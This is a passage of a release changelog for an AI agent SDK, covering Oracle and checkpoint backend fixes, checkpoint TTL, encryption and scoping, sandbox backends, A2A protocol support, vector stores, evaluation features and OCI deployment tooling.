  oracledb only when a wallet is given. A database created without mutual TLS
  has no wallet, and naming its TNS directory as `wallet_location` (the only
  way to resolve an alias before) made the driver look for a wallet file there
  and fail with `DPY-6005`. `wallet_location` alone still doubles as the TNS
  directory, so wallet users see no change. The `oracle://` approval-store and
  report-store specs take `config_dir=` and a bare one reads
  `ORACLE_CONFIG_DIR` (else `TNS_ADMIN`) from the environment; the Oracle
  notebooks require `ORACLE_WALLET` only for an alias that nothing else
  resolves. The [Oracle Database 26ai](docs/concepts/oracle-26ai.md) page
  describes the TLS-only path. (#347) A wallet named by the spec or
  `ORACLE_WALLET` keeps its own TNS directory: neither variable is applied
  over it. The spec a store reports carries its `config_dir=` and `wallet=`
  percent-encoded, and `OracleReportStore.spec` now carries them at all, so a
  store built with a TNS directory reopens from its own spec.

### Fixed

- **`Mem0MemoryManager` honours its page size on mem0ai 2.x.** mem0 2.0
  renamed the page-size argument of `search()` and `get_all()` from `limit`
  to `top_k` and ignores keywords it does not know, so every retrieval
  fetched mem0's default of twenty rows: a `retrieve_limit` above twenty was
  silently capped and a smaller one fetched more than it kept. The manager
  now passes the name the installed release declares, `limit` on releases
  before 2.0.
- **Every other Oracle backend provisions its table the same way.**
  `OracleCheckpointSaver`, `OracleStore`, `OracleVectorStore`,
  `OracleApprovals`, `OracleAuditTrail` and the evaluation `OracleReportStore`
  had the same first-time DDL: every concurrent first operation on a fresh
  table ran the `CREATE` statements, and two processes starting together
  failed with `ORA-00955`, `ORA-00054` or `ORA-04020`. They now share one
  provisioning helper: one pass per instance under a lock, a `CREATE`
  another process won reads as created, a lock collision with that
  process is retried a few times.
- **A burst of writers on one `OracleAuditTrail` no longer deadlocks.**
  `record()` held the trail's lock while waiting for a pooled connection,
  and reloading the chain held a connection while waiting for the lock; with
  the default two-connection pool, eight threads recording at once stopped
  for good. The reload now takes the lock before the connection, the order
  `record()` uses.

### Changed

- **Community links.** The README, `CONTRIBUTING.md` and the documentation
  footer link GitHub Discussions (questions, ideas, show and tell), the
  `good first issue` briefs and the `roadmap` label (#465).

## [6.0.0] - 2026-11-17

### Added

- **Router benchmark harness.** The routing corpus is a file of `EvalCase`
  objects (`benchmarks/router/cases.json`, tagged `labelled`, `shape:<id>`,
  `trap`, `injection`, `ambiguous`) and `locus.router.benchmark` adapts
  selection to `EvalRunner`'s contract: a typed target that takes any
  `RequestClassifier` in the router's front seam, a free-form baseline that
  may name an unregistered id, and `router_gate`, which holds the typed
  router to the baseline on the whole corpus and on the traps, to 100%
  bounded under injection and, for a classifier under test, to no per-case
  regression (`regressions` lists the cases either way). Every target
  answers a protocol id, `unbounded` or `refused`, and retries a transient
  provider error before refusing; nothing is built or run.
  `scripts/router_benchmark.py` runs it against a model and stores the
  reports; `tests/integration/test_router_classifier_gate.py` is the same
  gate behind `RUN_ROUTER_BENCHMARK=1`, and the routing benchmark beside it
  reads the same file. (#342)
- **Checkpoint TTL.** Every checkpointer takes `ttl=` (seconds or a
  `timedelta`): a checkpoint expires that long after its save and is then
  neither loaded, listed nor forked, and `await cp.expire()` removes what has
  expired and returns the count. Redis gets its own `EXPIRE` on every key a
  thread writes (the index hash and the tool-effect ledger's sidecar
  included; the index's expiry only ever lengthens, so a shorter-lived save
  never hides the longer-lived checkpoints); PostgreSQL, MySQL and
  `PgCheckpointer` keep an `expires_at` column, added to an existing table
  by the first save made with a `ttl` — a checkpointer without one issues
  no DDL and filters on the column only where it exists; the in-memory,
  file, S3, OCI Object Storage and HTTP checkpointers record it beside the
  checkpoint, and a load of a thread's latest falls back to its newest
  live checkpoint when the pointer names an expired one. (#298)
- **Checkpoint encryption at rest.** `EncryptedSerializer` (AES-256-GCM via
  `cryptography`, `pip install "locus-sdk[encryption]"`) seals the state
  before any backend stores it: `encryption=` on every checkpointer, a key
  or a `key_provider` callable for a vault fetch, `previous_keys` for
  rotation, and a versioned envelope that keeps the iteration readable and
  is bound to its place — the stored thread id, the checkpoint id and the
  iteration are the cipher's associated data, so a ciphertext moved to
  another thread or checkpoint, or an envelope whose iteration was edited,
  is refused. With encryption configured a plaintext checkpoint is refused
  too; `EncryptedSerializer(..., allow_plaintext=True)` loads it with a
  warning, for migrating a store written before encryption was turned on.
  The listing fields — ids, times, iteration, size, parent and the metadata
  passed to `save()` — stay in the clear so `list()` works without the key.
  (#298)
- **Per-application and per-user scoping.** `CheckpointScope(app_id=,
  user_id=)` on every checkpointer (`scope=`) or per run (`agent.run(…,
  scope=…)`, also `arun`, `run_sync`, `resume`, `continue_turn`) stores a
  thread under `app=<app_id>/user=<user_id>/<thread_id>` — a key, directory
  or object prefix, the `thread_id` column's prefix on SQL — so the same
  `thread_id` under another scope is a miss, not another tenant's thread.
  Each segment of the stored id is percent-encoded, so no thread id can
  spell a scope marker, an app-only scope sees app-level threads only, and
  an unscoped checkpointer never resolves a scoped id; a run's scope is
  resolved once and carried by a view of the checkpointer
  (`cp.with_scope(scope)`), never a context variable, with `scope=None`
  inheriting the checkpointer's scope and `CheckpointScope()` explicitly
  unscoped; `list_threads(scope=)` lists one scope, and unscoped data stays
  reachable with no scope. (#298)
- `python -m locus.runner` takes its workspace from `LOCUS_WORKSPACE` when
  set, for a runner started outside an OpenShell sandbox (a gateway's local
  box driver, a CI job); unset, it works on `/sandbox` as before.
- **`locus audit verify --format json`.** The verification of an exported
  audit trail as data: `{"file", "verified", "records", "keys",
  "head_checked"}` on stdout for both outcomes, where the command printed
  prose only and a job archiving its results had to scrape it. Exit codes
  are unchanged: 0 when the trail verifies, 1 when it does not. (#483)
- **`locus eval gate --markdown` and `GateResult.to_markdown()`.** The
  gate's verdict as Markdown with one table row per failed check, for a
  pull-request comment, the way `eval diff` and `eval summary` already
  render with `--markdown`. The exit code is still the gate's verdict. (#484)
- **`HeatWaveVectorStore` — MySQL HeatWave vector store** (#299). Documents
  live in one InnoDB table with a `VECTOR(n)` column, a `JSON` metadata
  column and a `FULLTEXT` index on the content; the store mirrors
  `OracleVectorStore`'s surface (`add`, `add_batch`, `get`, `delete`,
  `search`, `count`, `clear`, `close`) plus `hybrid_search`, which blends
  `DISTANCE()` similarity with `MATCH ... AGAINST` relevance client-side the
  way the Elasticsearch store does. It probes the server once: HeatWave
  MySQL computes and orders by `DISTANCE()` on the server
  (`server_side_distance=True`); community MySQL 9+ has the `VECTOR` type
  but no `DISTANCE()`, so the store fetches up to `candidate_limit` rows and
  ranks them here. Metadata filters are `JSON_EXTRACT` equality predicates
  with the path and the value bound as parameters. Blocking driver calls run
  on worker threads (`asyncio.to_thread`), so the pooled connections never
  bind to an event loop. New `heatwave` extra (the same
  `mysql-connector-python` the `mysql` checkpoint extra installs), lazy
  export from `locus.rag.stores`, docs rows and a HeatWave vs community
  MySQL section, and the shared conformance suite behind `HEATWAVE_DSN`.
- **Control-layer conformance fixtures.** `conformance/v1/` holds the test
  vectors a port of the governance core proves parity against: canonical
  JSON digests in both escaping modes, unsigned, signed and rotated-key audit
  trails with a file per tamper class and the `AuditReport` each yields,
  policy documents with their hash, lint findings and decisions, malformed
  documents with the error key, approval digests, ids and decision
  sequences, and the exact `action-admission` line an admission writes.
  `scripts/conformance_export.py` regenerates them from a fixed clock and
  fixture keys; a unit test fails on any difference, so a format change is a
  deliberate `v2`. A dependency-free Node script under
  `conformance/v1/tools/` recomputes the digests and verifies the signatures
  from the other side. (#343)

### Changed

- **Changed in 6.0: `Agent(tool_call_integrity=...)` defaults to `True`.**
  Every tool call is signed as the model's response is parsed and verified
  before it runs, so a hook that rewrites `event.arguments` must call
  `event.resign(by="MyHook")` or the call is refused with a
  `ToolCallIntegrityError`; the built-in `GuardrailsHook` redaction and
  `ExternalHooks` rewrites already do. Pass `Agent(tool_call_integrity=False)`
  to keep the 5.x behaviour. (#450)
- **Unscoped thread ids that spell a scope marker are stored encoded.** A
  thread id of the form `app=…` or `user=…` (or beginning `app%` /
  `user%`) on a checkpointer with no `scope=` is now stored
  percent-encoded (`user=alice/chat` as `user%3Dalice%2Fchat`), so the
  bare stored id can only ever be another tenant's scoped thread. A thread
  of that exact shape written by an earlier release is no longer found
  under its bare id: load it through `CheckpointScope(user_id="alice")`
  (the bare id parses as that scope's thread `chat`) or rename it before
  upgrading. Every other unscoped id keeps its bare stored form. The
  adapter's `exists()` now reads the document to honour a recorded expiry
  (one extra round trip), and a file checkpointer names its directories
  by percent-encoding the characters outside `[A-Za-z0-9_-]`, reading a
  directory an earlier release named lossily while its files record the
  thread. (#298)
- **LiteLLM gateway example: the platform pieces the how-to promised are
  wired (#269).** `examples/litellm-gateway/` gains `config.platform.yaml`
  — the gateway of `config.yaml` plus the OpenTelemetry callback and the
  Redis response cache; `docker-compose.yml` selects it when `REDIS_URL` is
  set and starts a redis sidecar under the `cache` profile, with the
  Langfuse variables passed through for the alternative callback. Both
  configs carry an in-process PII guardrail (LiteLLM's content filter masks
  US SSNs and card numbers before the upstream call; Presidio is documented
  as the alternative). `helm-values.yaml` now uses the keys the chart reads
  (`environmentSecrets` instead of the ignored `envFrom`, the master key
  from the same Secret, an external Postgres without the bundled
  StatefulSet). The how-to gains Observability, Caching and Guardrails
  sections and the sequence to verify the Helm install on a cluster, which
  the maintainers have not run. `tests/unit/test_litellm_gateway_example.py`
  keeps the two configs in step; `tests/integration/test_litellm_gateway_platform.py`
  drives the guardrail and the cache against a live gateway.
- **`RequestClassifier` and `ProtocolPicker`, the router's two seams.**
  `Router(classifier=...)` takes any `async classify(text) -> GoalFrame` in
  place of the extractor agent, which is now wrapped in
  `AgentFrameExtractor`, the default implementation of the same protocol;
  `CognitiveCompiler(protocol_picker=...)` takes any `ProtocolPicker`, of
  which `LLMProtocolPicker` is the one that ships. Behaviour is unchanged
  by default. (#342)
- **Router: LOW-complexity requests go to `direct_response` before any
  goal gate.** A frame at `Complexity.LOW` whose risk is within
  `direct_response`'s `risk_max` compiles to `direct_response` whatever its
  `primary_goal`; `router.protocol.selected` reports
  `method="low_complexity_direct"` and `explain()` mirrors it. The
  `PolicyGate` still runs, a `direct_response` the gate denies sends the
  frame down the ordinary filter-and-rank path, and
  `CognitiveCompiler(low_complexity_direct=None)` turns the rule off.
  `direct_response` also handles `DIAGNOSE` now, so a LOW-complexity
  diagnosis ranks the direct answer first by rule while MEDIUM and HIGH
  stay on `specialist_fanout`. (#342)
- **Docs: notebook 78's captured output, concept pages that link their
  notebooks, the environment-variable reference completed from the source,
  and `Example:` sections on `BaseStore`, `InMemoryStore`, `register_provider`
  and `list_checkpointers`.** The concession-approval page shows the offline
  run (#485); the OCI Responses, multi-modal providers, events, SSE catalogue
  and control-layer pages link the notebooks that exercise them (#486); the
  variables the SDK reads but the page omitted are listed (#487); the four
  docstrings carry an example a test executes (#488, #489).

### Deprecated

- **Reading a Redis checkpoint index written by a release before this one.**
  `redis_checkpointer()` still reads the `<thread_id>:_checkpoints` JSON
  string an earlier release kept and moves it into the index hash on the
  thread's next save or removal, with a `LocusDeprecationWarning` when it
  does; that read ends in 7.0.0. Upgrade the processes that share one Redis
  store together: one still on the earlier release lists only the
  checkpoints it wrote itself after the move, and nothing else is lost.

### Removed

- **Removed in 6.0: the `locus.security` compatibility shim.** The old import
  path no longer resolves; `locus.control` is the import path for the names it
  forwarded (`Evidence`, `Severity`, `ground_finding`, `verify`, the taxonomy
  enums, …). The security-domain names it used to forward left Locus with the
  `locus-sdk-security` package in 5.6.0. (#464)
- **Removed in 6.0: the `locus.loop` package.** `ReActLoop`,
  `ReActLoopConfig`, `create_react_loop`, `LoopRunner`, `BatchRunner`,
  `StreamingCollector`, `create_runner`, the nodes and the router no longer
  import; `Agent` (`agent.run`, `agent.arun`), `EvalRunner` and `StateGraph`
  conditional edges are the supported forms, as the 5.x deprecation warning
  said.
- **Removed in 6.0: `FallbackChain.last_tier`.** The attribute was shared by
  every call on the chain; read the per-call `response.metadata["fallback"]`
  or `locus.models.fallback.served_tier()` instead.
- **Removed in 6.0: the `tool` key on the `tool.integrity.refused` payload**
  (event bus and `agent.tool.integrity.refused` audit entries). Read
  `tool_name`, the key `ToolCallIntegrityError.tool_name` and the audit
  entries use.

### Fixed

- **Two processes creating the PostgreSQL checkpoint table at the same instant
  no longer fail.** `postgresql_checkpointer()` and `PgCheckpointer` took
  `CREATE TABLE IF NOT EXISTS` for atomic; the loser hit the `pg_type` unique
  index. The first-time DDL now runs under a transaction-scoped advisory lock
  on the table name and re-probes before creating.
- **`LOCUS_FRONTIER_MODEL` turns the knob it names.** The rogue-agent challenge
  showed the variable in its banner but ran a pinned model; `build_agent()`
  now uses it, and the default is the model it pinned.
- `python -m locus.runner` reports every command the harness ran as a
  `harness.exec` record. The runtime drained its exec records by replacing
  the list the harness appends to, so only commands before the first tool
  completion ever reached the gateway.
- **Two processes saving to one thread no longer lose checkpoint-index
  entries** (`redis_checkpointer()`, `postgresql_checkpointer()`,
  `mysql_checkpointer()`, `opensearch_checkpointer()`). The adapter's
  `<thread_id>:_checkpoints` index was a read-modify-write that only a
  per-process lock serialised, so two adapter instances over one store
  dropped entries (19 of 20 in the model of #301, far fewer on a live
  store). Each backend now keeps the index in an operation its store
  makes atomic — a Redis hash (`HSET` / `HDEL`), a single `UPDATE` of the
  index row's JSON array on PostgreSQL and MySQL, a scripted `_update` on
  OpenSearch — behind the new `CheckpointIndexStore` protocol
  (`locus.memory.backends`), which `StorageBackendAdapter` uses when the
  store provides it and falls back to the locked read-modify-write
  otherwise. Ordering, `max_checkpoints_per_thread`, `fork`, `list` and
  the tool-effect ledger behave as before; a Redis index written by an
  earlier release is read as before and moved into the hash on the
  thread's next save. (#301)
- **Index follow-ups to the fix above.** `opensearch_checkpointer()` answers
  `False` from an index removal only when the index document does not
  exist; a version conflict, an authorisation failure or a script error
  propagates instead of leaving the deleted checkpoint listed.
  `redis_checkpointer()` moves a legacy index string into the hash under a
  `WATCH`, so the process that loses the migration race no longer puts back
  an entry the winner had just removed, and the migrated hash carries the
  configured `ttl_seconds` even when a removal is what migrates it.
  `StorageBackendAdapter.delete(thread_id, checkpoint_id)` is `True` when it
  removed an index entry whose checkpoint was already gone.
- **`oracle_checkpointer()` keeps the checkpoint index atomically too.** The
  Oracle backend was the one shipped store still on the adapter's locked
  read-modify-write, so two processes saving to one thread through it could
  lose index entries (#301). `OracleBackend` now implements
  `CheckpointIndexStore`: each save or removal reads the
  `<thread_id>:_checkpoints` row under `SELECT ... FOR UPDATE` and rewrites
  it in the same transaction, so concurrent writers queue on the row lock
  and each sees what the previous one committed; two first writers racing
  on the row's insert meet the primary key, and the loser retries against
  the winner's row. `OracleSyncBackend` mirrors the four methods, and the
  backend reads its JSON columns through one helper that accepts every
  shape the driver returns (dict, string, sync or async LOB).
- **Two writers saving the same key through `OracleBackend` at once no
  longer fail.** `save()` is a `MERGE`, and for a key neither writer has
  seen both take its `INSERT` branch; the loser met the primary key
  (`ORA-00001`) on the shared `<thread_id>:latest` row and the save raised.
  `save()` now repeats the `MERGE` once in that case, and the row the
  winner committed takes the `UPDATE` branch. The first-time DDL raced
  the same way, worse: every concurrent first save ran `CREATE TABLE` and
  `CREATE INDEX`, and the losers failed with `ORA-00955`, `ORA-00054` or
  `ORA-04020`. A backend now provisions once per process under a lock, a
  `CREATE` another process won reads as created, and a lock collision with
  that process's DDL or first writes is retried a few times, the way the
  PostgreSQL backend serialises its own first-time DDL.
- **A backend with only some of the `CheckpointIndexStore` methods is no
  longer taken for one without any.** `StorageBackendAdapter` fell back
  silently to its locked read-modify-write when a store defined one, two or
  three of the four methods, so a typo in a backend's method name put it on
  the racy path with no signal. The adapter now warns (`LocusWarning`),
  naming the methods present and missing, and `index_methods_present()` in
  `locus.memory.backends.checkpoint_index` lists what a store implements.

## [5.6.0] - 2026-11-17

### Added

- **`on_request` / `on_response` on the HTTP-backed OCI models.**
  `OCIResponsesModel` and `OCIChatCompletionsModel` (and their configs)
  take a pair of sync callables that see each outgoing `httpx.Request`
  after signing and each `httpx.Response` as its headers arrive — the seam
  for request-shape tests and for seeing what goes on the wire when
  debugging, where reaching into `model._http_client()` to attach httpx
  event hooks was the only way. Both are `None` by default and install
  nothing; `model_kwargs` carries them through the `oci:` factory.
- **Time travel on every checkpointer.** `checkpointer.list(thread_id)`
  describes a thread's checkpoints newest first as `CheckpointInfo`
  records (id, write time, the state's iteration, the checkpoint's size
  as that backend stores it, the checkpoint it descends from — `None`
  only for a thread's first — and, for a fork, the thread it came from);
  `checkpointer.fork(thread_id, checkpoint_id)` starts a new thread from
  any of them, with the thread's tool-effect ledger copied up to that
  step and no further, so a run on the fork never replays what the
  parent did past the fork point; `agent.run(..., from_checkpoint=...)`,
  `arun`, `run_sync` and `agent.resume(..., from_checkpoint=...)`
  continue a thread from a past checkpoint, the run's first lasting save
  recording it as its parent and the rest following on, so the thread's
  history shows the branch as a chain; the checkpoint run from is never
  deleted. `Agent.fork` and `StateGraph.afork` go through the
  checkpointer's `fork`. Every `BaseCheckpointer` has the surface through
  the base defaults; the in-memory, file, adapter-wrapped (Redis,
  PostgreSQL, MySQL, OpenSearch, Oracle), S3, OCI Object Storage and
  `PgCheckpointer` backends read the step fields without loading the
  state, and the versioned `OracleCheckpointSaver` (the reference, one
  row per checkpoint with a parent link) gains `fork` and `list` too.
  `max_checkpoints_per_thread` on `MemoryCheckpointer`, `S3Backend`,
  `OCIBucketBackend`, `StorageBackendAdapter` and the `*_checkpointer()`
  factories bounds a thread's history (`FileCheckpointer` and
  `PgCheckpointer` already had one); no bound ever trims a ledger
  sidecar, and the object-store backends order checkpoints saved within
  one second by the write time in their own metadata, not the listing's
  coarse modification time. `draw_mermaid_history(checkpointer,
  *thread_ids)` and `StateGraph.adraw_mermaid_history` draw the
  histories with a fork as a branch of its parent (node ids stay
  distinct for thread ids that differ only in punctuation; labels escape
  Mermaid's specials). The checkpointers page has the per-backend table;
  notebook 50 forks a thread on the in-memory checkpointer.
  (`locus.memory.time_travel`; #454)
- **`SandboxBackend`: the harness workspace as a documented protocol.** Every
  harness backend now implements it over `WorkspaceBackend`: a lifecycle
  (`state`, `start()`, `stop()`, `close()`, each idempotent), declared
  `ResourceLimits` (a `max_exec_s` is enforced by clamping every `exec`
  timeout), and `add_exec_hook()`, which hands an `ExecRecord` of every
  command the backend runs to whoever holds it — after the command, so a
  hook that raises is logged and the result still reaches the caller.
  `SandboxMixin` gives a backend of your own all of it by overriding
  `_start`, `_stop` and `_destroy`.
  `locus.harness.testing.assert_backend_conformance(factory)`
  is the conformance kit: the file, shell, deadline, background-command and
  protocol checks the tools assume, run on a backend and reported together;
  `run_conformance(backend)` does the same without closing it.
- **`SSHSandboxBackend`.** Any host with `sshd` as a workspace (the `ssh`
  extra, `paramiko`): commands run under a watchdog on the host so a deadline
  kills the process group where it runs, both streams come back in order,
  files move over SFTP with a `cat` fallback that checks the byte count,
  host keys are checked against `known_hosts` or a pinned `host_key=` (a key
  accepted under `known_hosts="accept-unknown"` stays in memory; the user's
  file is never written), and `via=SSHJump(...)` connects through a bastion.
- **`OCIContainerInstanceBackend`.** An OCI Container Instance as the
  Oracle-native remote sandbox (the `oci-container` extra): `create()`
  provisions the instance from an image with `sshd` or a package manager,
  bootstraps `sshd` with a key pair generated for the backend, reads the
  container's host keys from its log and connects with them pinned, directly
  or through an OCI Bastion port-forwarding session for a private subnet
  (`bastion_session_ttl=` sets its lifetime; a restart past it makes a new
  one). A container or bastion that reports no host key is refused unless
  `known_hosts="accept-unknown"` is passed. `stop()`/`start()` restart the
  instance and `close()` deletes it and the session.
- **`E2BBackend` and `DaytonaBackend`.** Thin adapters over the two hosted
  sandbox services' Python clients (the `e2b` and `daytona` extras), checked
  with stand-ins; the live tests run when the service's API key is set.
- **`SandboxSpec` and `open_sandbox()`.** A sandbox named in configuration:
  `backend="local" | "ssh" | "oci-container" | "oci-sandbox" | "openshell"
  | "e2b" | "daytona" | "memory"` plus `root`, `env`, `limits`, a
  `WarmPoolHint` and the backend's `options`; `from_mapping()` reads it from
  a parsed YAML or JSON document and refuses unknown keys;
  `register_backend()` adds a name. `SandboxPool` / `open_pool(spec)` keep
  `warm_pool.ready` sandboxes created ahead of need, and the hint's `name`
  reaches a service-side pool (OCI GenAI Sandbox warm pools). The new
  [sandbox backends](docs/harness/backends.md) page documents the protocol,
  the kit and each backend's prerequisites.
- **Durability modes.** `Agent(durability=...)`, and `durability=` on
  `run`, `arun` and `run_sync`, say when a run writes its iteration
  checkpoints: `"sync"` (the default, and what every earlier release did)
  awaits each one before the next model call; `"async"` schedules it and
  awaits every pending write before the run's final save; `"exit"` writes
  once at the end of the run. The final save and the save before an
  interrupt are awaited in every mode. `GraphConfig.durability` does the
  same for a `StateGraph`'s per-step saves. Every checkpointer gets the
  modes through the protocol; none needed code of its own.
  (`locus.agent.durability`)
- **Tool-effect ledger.** With `durability="async"` or `"exit"` (or
  `Agent(tool_ledger=True)` in any mode) the executor records every
  executed tool call in the thread's checkpointer the moment it returns,
  keyed by `(thread id, step, tool name, canonical arguments)`, as
  checkpoints of the sidecar thread `<thread_id>~ledger`. A run that
  continues the turn after a crash — `Agent.continue_turn(thread_id)`,
  the new `Agent.resume(invocation_id=..., thread_id=...)`, or
  `Agent.run(..., invocation_id=...)` under the id the crashed run was
  started with — replays a recorded call instead of running the tool
  again and runs only the calls with no record; `ToolResult.replayed`
  marks a replayed result. `continue_turn` now also picks up a turn none
  of whose checkpoints landed, from the ledger's manifest. Tools not
  marked idempotent run at least once; `Agent(rerun_idempotent_on_replay=
  True)` lets `idempotent=True` tools run again on replay instead. The
  turn's final save clears the ledger. Temporal and DBOS segments record
  into the same ledger, and `run_agent_segment(kind="continue")` finishes
  an interrupted segment by replaying it. The checkpointers page has an
  overhead table for each mode on the in-memory and PostgreSQL
  checkpointers. (`locus.memory.ledger`; #453)
- **A2A: every binding the specification defines.** Next to JSON-RPC,
  `A2AServer` serves the HTTP+JSON binding (`POST /message:send`,
  `GET /tasks/{id}`, `POST /tasks/{id}:cancel`, the push-config resources,
  server-sent events for `message:stream` and `tasks/{id}:subscribe`) on the
  same app, and the gRPC binding (`lf.a2a.v1.A2AService`, all eleven RPCs)
  on `grpc_port`, behind the new `a2a-grpc` extra. The card's
  `supportedInterfaces` lists what is on (`transports=`); every binding lands
  in one set of handlers and reports the same `ErrorInfo` reason on a
  failure. `A2AClient.connect(url, prefer=[...])` / `from_card(card, ...)`
  pick a binding from the card in preference order and move to the next one
  when an interface is unreachable; `binding=` selects one outright.
  `SubscribeToTask` now streams a task's live events after the snapshot.
- **A2A push notifications.** `A2AServer(push_notifications=
  PushNotificationSettings(...))` delivers every status and artifact change
  to the webhooks a task registers (in `SendMessage`'s configuration or with
  the `*TaskPushNotificationConfig` methods), with the token and
  `Authorization` the config asks for, retries, and a URL policy that refuses
  private addresses unless told otherwise. `PushNotificationSigner` signs
  each body (Ed25519) and publishes the key at `/.well-known/jwks.json`;
  `PushNotificationReceiver` is the client-side webhook that checks the token
  and the signature. `send_message(..., push_notification_config=...,
  blocking=False)` returns the task at once and runs it in the background.
- **A2A interrupt mapping.** A run that pauses for a person — `ask_user`, or
  an approval hold from `gate_tool(on_refusal="interrupt")` — surfaces as the
  task state `input-required` with the question (or the hold summary) as the
  status message. The peer's next message on the task resumes the run through
  `Agent.resume()`; for a hold its first word decides (`approve` / `deny`),
  recorded on the approval store passed as `A2AServer(approvals=...)`. An
  approved hold performs the call once; a denied hold ends the task
  `rejected`.
- **`locus a2a card AGENT`** writes a v1.0 agent card from the agent's tools,
  skills, streaming capability and the transports named (`--transport`,
  `--grpc-port`, `--push`); `--serve` runs the server with that card.
  `card_from_agent()` is the same in code.
- **Six more vector stores.** `MilvusVectorStore` (Milvus server, Zilliz
  Cloud, or embedded Milvus Lite from a local file), `WeaviateVectorStore`
  (local, Weaviate Cloud or embedded), `ElasticsearchVectorStore`
  (`dense_vector` k-NN with a `flattened` metadata field),
  `RedisVectorStore` (Redis Query Engine `VECTOR` fields with `TAG`
  filters on declared metadata keys), `MongoDBAtlasVectorStore`
  (`$vectorSearch`, `ensure_index()` creates the Atlas index) and
  `PineconeVectorStore` (serverless indexes). Each sits behind the existing
  `VectorStore` protocol with `metadata_filter` and has its own extra:
  `[milvus]`, `[weaviate]`, `[elasticsearch]`, `[redis-vector]`,
  `[mongodb]`, `[pinecone]`; `[rag]` includes them all. The shared
  conformance suite (`tests/unit/rag/store_conformance.py`) runs
  unconditionally against the in-process stores — in-memory, Qdrant, Chroma
  and Milvus Lite — and against the served ones (Weaviate, Elasticsearch,
  Redis, MongoDB Atlas, Pinecone) only when the environment points at a
  running service. Closes #460.
- **Three more rerankers.** `LLMReranker` has any registered chat model
  (`"oci:openai.gpt-4.1"`, or a model object) grade the candidates in
  batches from a fenced prompt, so reranking needs no dedicated endpoint;
  `JinaReranker` and `VoyageReranker` call the hosted rerank APIs over
  `httpx` with `JINA_API_KEY` / `VOYAGE_API_KEY`.
- **Hybrid search, one switch.** `RAGRetriever(hybrid=True, hybrid_alpha=…)`
  calls `store.hybrid_search(query_text, query_embedding, alpha=…)` on
  stores implementing the new `HybridSearchable` protocol — Oracle
  Database 26ai, OpenSearch, Elasticsearch, Weaviate and Milvus
  (`enable_hybrid=True`) — with the same `alpha` meaning everywhere
  (`1.0` vector only, `0.0` lexical only). Stores without hybrid search
  fall back to vector-only search with one logged warning;
  `supports_hybrid_search(store)` and `retriever.hybrid_supported` report
  the capability, `retrieve(..., hybrid=…)` overrides it per call and
  `hybrid_kwargs` passes store-specific options such as Oracle's
  `use_text_index`. `OpenSearchVectorStore` gains `hybrid_search`
  (k-NN and BM25 legs blended client-side, no search pipeline needed).
- **Notebook 52** adds the keyless Milvus Lite path with hybrid search and
  the LLM reranker, and `examples/config.get_embedder()` builds
  `OCIEmbeddings` when `LOCUS_EMBEDDING_PROVIDER=oci` (or when only an OCI
  profile is configured), so the RAG notebooks run on OCI Generative AI
  without an OpenAI key.

- **Evaluators over the run's path.** `TrajectoryMatch` (`strict`,
  `unordered` or `subset`), `ToolSelection` (recall and precision over the
  tools chosen, with `forbidden` tools) and `ArgumentCorrectness` (one tool's
  arguments against the expected ones, compared under the tool's parameter
  schema with absolute, per-argument and relative tolerances) read the
  evidence ledger with no model call. Each lives on an `EvalCase` under
  `evaluators`, is one check named by its label, loads from a case file by
  `kind`, enters the suite fingerprint, and leaves a typed
  `EvaluatorVerdict` with its provenance in `EvalResult.evaluations`. The
  runner fills an `ArgumentCorrectness` schema in from the tool on the agent
  under test.
- **A simulated user for multi-turn cases.** `EvalCase(simulated_user=
  SimulatedUser(persona=..., goal=..., max_turns=..., stop_on=[...]))` has a
  model play that user against the agent in `arun()`, opening with the case
  prompt, until the goal is met, a stop phrase appears or the turn budget
  runs out. `EvalRunner(simulator=UserSimulator(model))` names the model; the
  judge's is used otherwise. The whole conversation is graded: every reply
  and tool call for the checks and evaluators, the full transcript for the
  judge; `EvalResult.transcript` and `stopped_by` keep what happened, and a
  conversation that hit the budget fails `simulated_user:goal_met`. With a
  checkpointer on the agent each turn continues one thread; without one the
  transcript is carried in the prompt.
- **Online evaluation.** `OnlineEvaluator(template, judge=, sampler=,
  budget=)` subscribes to the event bus, rebuilds each run from its `agent.*`
  events, keeps the runs `every_nth(n)` or `fraction(share)` pick within an
  `OnlineBudget` (total, per minute, in flight), and grades them in the
  background with the same checks and judge as a suite through the new
  `EvalRunner.agrade(case, result)`. `attach(run_id, prompt=, output=,
  arguments=)` supplies what the bus does not carry; `submit(prompt, result)`
  grades a result the application holds. `report()` is an `EvalReport` whose
  fingerprint is the template's, so online reports diff and trend as one
  suite.
- **Persisted reports and `locus eval trend`.** `report_store(spec)` opens a
  `ReportStore`: a directory, an Oracle AI Database table
  (`OracleReportStore`, headline figures in columns and the report as JSON),
  an OCI Object Storage bucket (`OCIBucketReportStore`) or an S3-compatible
  bucket (`S3ReportStore`), from `file://`, `oracle://`, `oci://` and `s3://`
  specs or `LOCUS_EVAL_STORE`. `trend(store, suite=, last=)` reads the last
  reports of a suite back with the pass and average deltas between them and
  marks a fingerprint change rather than reading it as a regression.
  `locus eval run --store <spec> --suite <name>` keeps the report after a run
  and `locus eval trend --store <spec> --suite <name>` prints the trend,
  exiting 1 when the newest report is worse than the one before it. Notebook
  56 gains a trajectory case and a simulated-user case.
- **`locus deploy`: the agent server on OCI.** `locus deploy init` writes a
  deployment directory: Terraform roots for OCI Container Instances, OKE (a
  bundled Helm chart installed through the Helm provider) and OCI Functions,
  a registry root for the OCIR repository, a Dockerfile per image shape
  (Oracle Linux 9, Python 3.12, non-root) and `locus-deploy.yaml`, the one
  file a person edits. `plan`, `apply` and `destroy` run Terraform for the
  chosen target; `apply` builds the image for the chosen architecture and
  pushes it between the registry root and the target root; `plan`, `apply`
  and `destroy` take `--dry-run` to print every command. `init` never
  replaces an existing Dockerfile or `.dockerignore` without `--force`, only
  appends to a `.gitignore`, writes a `.dockerignore` that keeps Terraform
  state and tfvars out of the image, and takes `--sdk-wheel` to ship a
  locus-sdk build that is not on PyPI. The roots share one set of variables
  for the Oracle AI Database checkpointer, OCI Cache, OCI Object Storage and
  OCI Application Performance Monitoring, authenticate the container with its
  own principal (resource principal, instance principal or OKE workload
  identity, the new `oke_workload_identity` auth type that every OCI auth
  switch in the SDK accepts and that `resource_principal` detects on a pod)
  and take secrets as OCI Vault secret OCIDs: the image starts with
  `python -m locus.deploy.entrypoint`, which resolves every
  `<VAR>_SECRET_OCID` into `<VAR>` before uvicorn. The generated server
  refuses to start without its bearer key unless `allow_unauthenticated` is
  set, and a public Container Instance needs `server_api_key_secret_id` or
  that opt-out. `locus.deploy.functions` runs the `AgentServer` app behind
  the Fn FDK, so the same server answers `oci fn function invoke` and API
  Gateway requests. New extras: `deploy` (PyYAML) and `functions` (the Fn
